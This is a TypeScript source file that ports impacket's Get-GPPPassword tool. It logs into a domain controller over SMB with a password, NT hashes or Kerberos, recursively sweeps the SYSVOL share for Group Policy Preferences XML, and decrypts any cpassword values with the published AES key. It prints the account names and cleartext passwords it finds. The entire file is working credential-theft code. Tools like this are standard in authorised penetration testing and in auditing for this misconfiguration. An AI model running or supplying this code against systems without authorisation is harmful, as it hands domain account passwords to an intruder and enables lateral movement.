#!/usr/bin/env node
/**
 * jspacket - getGPPPassword
 *
 * TypeScript port of impacket's examples/Get-GPPPassword.py.
 *
 * Finds and decrypts Group Policy Preferences passwords (cpassword) left in
 * SYSVOL. Point it at a domain controller to sweep the whole share, or hand it
 * a saved XML file with -xmlfile.
 */

import { parseArgs } from 'node:util';
import { readFileSync } from 'node:fs';
import { createDecipheriv } from 'node:crypto';
import { createInterface } from 'node:readline';
import {
  parseTarget,
  init as initLogger,
  info,
  debug,
  error as logError,
  normalizeArgs,
  initProxy,
  BANNER,
} from '@impacket/examples';
import { SMBConnection } from '@impacket/smb-connection';
import {
  FILE_READ_DATA,
  FILE_SHARE_READ,
  FILE_NON_DIRECTORY_FILE,
  SMB_FILE_ATTRIBUTE_DIRECTORY,
} from '@impacket/smb';

// The AES-256 key Microsoft published for GPP cpassword (MS-GPPREF B.1).
const GPP_KEY = Buffer.from(
  '4e9906e8fcb66cc9faf49310620ffee8f496e806cc057990209b09a433b66c1b',
  'hex',
);

function decryptCpassword(cpassword: string): string {
  const padded = cpassword + '='.repeat((4 - (cpassword.length % 4)) % 4);
  const blob = Buffer.from(padded, 'base64');
  const cipher = createDecipheriv('aes-256-cbc', GPP_KEY, Buffer.alloc(16));
  cipher.setAutoPadding(false);
  let clear = Buffer.concat([cipher.update(blob), cipher.final()]);
  const pad = clear[clear.length - 1] ?? 0;
  if (pad >= 1 && pad <= 16 && pad <= clear.length) {
    let valid = true;
    for (let i = clear.length - pad; i < clear.length; i++) {
      if (clear[i] !== pad) { valid = false; break; }
    }
    if (valid) clear = clear.subarray(0, clear.length - pad);
  }
  return clear.toString('utf16le').replace(/\0+$/, '');
}

interface Cred {
  file: string;
  user: string;
  password: string;
}

// Every GPP file keeps the cpassword and its account name as attributes on the
// same element. The account lives under different names per file type, so take
// the first non-empty one (an empty newName often precedes the real userName).
const USER_ATTRS = ['userName', 'accountName', 'runAs', 'username', 'newName'];

function scanXml(file: string, xml: string): Cred[] {
  const creds: Cred[] = [];
  for (const m of xml.matchAll(/<[^>]*\bcpassword="([^"]*)"[^>]*>/gi)) {
    const cpassword = m[1];
    if (!cpassword) continue;
    let user = '(unknown)';
    for (const attr of USER_ATTRS) {
      const v = new RegExp(`\\b${attr}="([^"]*)"`, 'i').exec(m[0])?.[1];
      if (v) { user = v; break; }
    }
    creds.push({ file, user, password: decryptCpassword(cpassword) });
  }
  return creds;
}

async function readShareFile(conn: SMBConnection, tid: number, path: string): Promise<Buffer> {
  const fid = await conn.openFile(tid, path, FILE_READ_DATA, FILE_SHARE_READ, FILE_NON_DIRECTORY_FILE);
  try {
    return (await conn.readFile(tid, fid, 0, null, false)) as Buffer;
  } finally {
    await conn.closeFile(tid, fid);
  }
}

async function sweep(conn: SMBConnection, tid: number, share: string, dir: string, creds: Cred[]): Promise<void> {
  const entries = (await conn.listPath(share, `${dir}\\*`)) as Array<{ name: string; attrib: number }>;
  for (const e of entries) {
    if (e.name === '.' || e.name === '..') continue;
    const full = dir ? `${dir}\\${e.name}` : e.name;
    if (e.attrib & SMB_FILE_ATTRIBUTE_DIRECTORY) {
      await sweep(conn, tid, share, full, creds);
    } else if (e.name.toLowerCase().endsWith('.xml')) {
      try {
        const data = await readShareFile(conn, tid, full);
        creds.push(...scanXml(full, data.toString('utf8')));
      } catch (err) {
        debug(`Skipping unreadable file ${full}: ${err}`);
      }
    }
  }
}

function report(creds: Cred[]): void {
  if (creds.length === 0) {
    info('No GPP passwords found');
    return;
  }
  for (const c of creds) {
    process.stdout.write(`[+] ${c.file}\n`);
    process.stdout.write(`      user: ${c.user}\n`);
    process.stdout.write(`      pass: ${c.password}\n`);
  }
}

async function main(): Promise<void> {
  const argv = normalizeArgs(process.argv.slice(2));
  const hasDebug = argv.includes('-debug') || argv.includes('--debug');
  const hasTs = argv.includes('-ts') || argv.includes('--ts');
  initLogger({ ts: hasTs, debug: hasDebug });
  console.log(BANNER);

  let opt: any;
  let positionals: string[];
  try {
    ({ values: opt, positionals } = parseArgs({
      args: argv,
      options: {
        xmlfile: { type: 'string' },
        share: { type: 'string', default: 'SYSVOL' },
        ts: { type: 'boolean', default: false },
        debug: { type: 'boolean', short: 'd', default: false },
        hashes: { type: 'string' },
        'no-pass': { type: 'boolean', default: false },
        k: { type: 'boolean', default: false },
        aesKey: { type: 'string' },
        port: { type: 'string', short: 'p', default: '445' },
        'dc-ip': { type: 'string' },
        'target-ip': { type: 'string' },
        timeout: { type: 'string', short: 't', default: '60' },
        proxy: { type: 'string' },
        help: { type: 'boolean', short: 'h', default: false },
      },
      allowPositionals: true,
      strict: false,
    }));
  } catch (e) {
    logError((e as Error).message);
    process.exit(1);
  }

  if (opt.help || (!opt.xmlfile && positionals.length < 1)) {
    console.log(`
usage: getGPPPassword [[domain/]username[:password]@]<target> [options]
       getGPPPassword -xmlfile <path>

Retrieve and decrypt Group Policy Preferences passwords from SYSVOL.

positional arguments:
  target                [[domain/]username[:password]@]<targetName or address>

options:
  -xmlfile PATH         Decrypt a saved GPP XML file instead of hitting SYSVOL
  -share NAME           Share to sweep (default SYSVOL)

authentication:
  -hashes LMHASH:NTHASH
  -no-pass              Don't ask for password
  -k                    Use Kerberos authentication
  -aesKey HEX           AES key for Kerberos

connection:
  -p, -port PORT        Destination port (default 445)
  -dc-ip IP             Domain controller IP
  -target-ip IP         Target IP
  -t, -timeout SEC      Connection timeout (default 60)
  -ts                   Adds timestamp to every logging output
  -debug                Turn DEBUG output ON
  -h, -help             Show this help message and exit
`);
    process.exit(0);
  }

  if (opt.xmlfile) {
    const xml = readFileSync(opt.xmlfile as string, 'utf8');
    report(scanXml(opt.xmlfile as string, xml));
    return;
  }

  initProxy(opt.proxy);

  const [domain, username, parsedPw, address] = parseTarget(positionals[0]!);
  const targetIp = (opt['target-ip'] as string) ?? address;
  let password = parsedPw;

  if (!password && username && !opt.hashes && !opt['no-pass'] && !opt.aesKey) {
    const rl = createInterface({ input: process.stdin, output: process.stderr });
    password = await new Promise<string>((resolve) => {
      rl.question('Password:', (ans) => { rl.close(); resolve(ans); });
    });
  }

  let lmhash = '', nthash = '';
  if (opt.hashes) {
    [lmhash, nthash] = (opt.hashes as string).split(':') as [string, string];
  }

  const conn = new SMBConnection(address, targetIp, {
    sessPort: parseInt(opt.port as string, 10),
    timeout: parseInt(opt.timeout as string, 10),
  });
  await conn.negotiateSession();

  if (opt.k || opt.aesKey) {
    await conn.kerberosLogin(
      username, password, domain ?? '', lmhash, nthash,
      (opt.aesKey as string) ?? null,
      (opt['dc-ip'] as string) ?? null,
      null, null,
    );
  } else {
    await conn.login(username, password, domain ?? '', lmhash, nthash);
  }

  const share = opt.share as string;
  const tid = await conn.connectTree(share);
  const creds: Cred[] = [];
  try {
    await sweep(conn, tid, share, '', creds);
  } finally {
    await conn.disconnectTree(tid);
    conn.close();
  }
  report(creds);
}

main().catch((err) => {
  logError((err as Error).message);
  process.exit(1);
});
